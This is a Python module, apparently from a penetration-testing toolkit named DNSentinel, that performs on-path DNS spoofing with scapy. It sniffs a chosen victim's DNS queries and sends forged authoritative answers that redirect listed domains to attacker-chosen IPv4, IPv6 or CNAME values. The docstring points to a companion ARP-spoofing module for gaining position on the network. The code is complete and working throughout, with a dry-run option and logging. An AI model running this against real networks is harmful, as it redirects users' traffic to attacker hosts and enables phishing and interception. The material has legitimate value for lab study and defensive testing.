"""On-path DNS spoofing / cache poisoning.

This is a direct evolution of the earlier scapy_dns_spoof_demo.py: same
core idea (sniff a query, race a forged answer back before the real
server's reply arrives), generalized to multiple domains via a map, with
structured logging and reporting instead of print().

The "attack" is being positioned to see the query at all (ARP spoofing,
a rogue AP, a compromised switch port, ...) - this module is the payload
that runs once you have that position. See attack/arp_spoof.py for the
positioning step, and the README's authorization section before you
point this at anything that isn't your own lab.
"""
from __future__ import annotations

from collections.abc import Callable
from dataclasses import dataclass

from scapy.all import DNS, IP, UDP

from ..core.dns_records import build_rr
from ..core.netutils import normalize_fqdn
from ..core.report import SessionReport


def build_spoofed_response(pkt, fake_value: str):
    """Pure packet-crafting step: given a sniffed query packet and the value
    to lie with, build the forged response. Kept free of any I/O so it's
    directly unit-testable. The record type (A / AAAA / CNAME) is inferred
    from `fake_value`, so the same code path spoofs IPv4, IPv6 and name
    redirections.
    """
    ip_layer = pkt[IP]
    udp_layer = pkt[UDP]
    dns_layer = pkt[DNS]

    spoofed_ip = IP(src=ip_layer.dst, dst=ip_layer.src)
    spoofed_udp = UDP(sport=udp_layer.dport, dport=udp_layer.sport)
    spoofed_dns = DNS(
        id=dns_layer.id,  # must match the real query's transaction ID
        qr=1,             # this is a response
        aa=1,
        qd=dns_layer.qd,  # echo the original question (list field, passed through as-is)
        an=build_rr(dns_layer.qd[0].qname, fake_value, ttl=60),
    )
    return spoofed_ip / spoofed_udp / spoofed_dns


def match_query(pkt, victim_ip: str, domain_fqdns: set[str]) -> str | None:
    """Return the matched domain (fqdn) if `pkt` is a DNS query from
    `victim_ip` asking about one of `domain_fqdns`, else None. Pure
    function, no scapy I/O - this is what the tests exercise directly.

    Scapy >=2.8 makes DNS.qd a PacketListField, so an absent question is
    `[]` rather than `None` - the falsy check below covers both.
    """
    if DNS not in pkt or pkt[DNS].qr != 0 or not pkt[DNS].qd:
        return None
    if IP not in pkt or pkt[IP].src != victim_ip:
        return None
    qname = pkt[DNS].qd[0].qname.decode(errors="ignore").lower()
    return qname if qname in domain_fqdns else None


@dataclass
class DNSSpoofer:
    iface: str
    victim_ip: str
    spoof_map: dict[str, str]  # domain -> fake value (A / AAAA / CNAME), no trailing dot
    report: SessionReport
    dry_run: bool = False  # build + log packets but never put them on the wire

    def __post_init__(self) -> None:
        self._fqdn_map = {normalize_fqdn(d): v for d, v in self.spoof_map.items()}

    def bpf_filter(self) -> str:
        return f"udp port 53 and src host {self.victim_ip}"

    def handle(self, pkt, send_fn: Callable, log) -> None:
        qname = match_query(pkt, self.victim_ip, set(self._fqdn_map))
        if qname is None:
            return
        fake_value = self._fqdn_map[qname]
        response = build_spoofed_response(pkt, fake_value)
        domain = qname.rstrip(".")
        if self.dry_run:
            log.warn(f"[dry-run] would spoof {domain} -> {fake_value} (victim {self.victim_ip})")
            self.report.add_event(
                "dns_spoof_dryrun", f"{domain} -> {fake_value}",
                victim=self.victim_ip, domain=domain, fake_value=fake_value,
            )
            return
        send_fn(response, iface=self.iface, verbose=False)
        log.good(f"spoofed {domain} -> {fake_value} (victim {self.victim_ip})")
        self.report.add_event(
            "dns_spoof_sent", f"{domain} -> {fake_value}",
            victim=self.victim_ip, domain=domain, fake_value=fake_value,
        )

    def run(self) -> None:
        from scapy.all import send, sniff

        from ..core import logging_utils as log

        log.banner("DNSentinel - attack dns-spoof" + (" [DRY RUN]" if self.dry_run else ""))
        log.info(f"iface={self.iface} victim={self.victim_ip}")
        for domain, fake_value in self.spoof_map.items():
            log.info(f"  rule: {domain} -> {fake_value}")
        log.info("Ctrl+C to stop\n")

        try:
            sniff(
                iface=self.iface,
                filter=self.bpf_filter(),
                prn=lambda pkt: self.handle(pkt, send, log),
                store=False,
            )
        except KeyboardInterrupt:
            log.info("stopped")
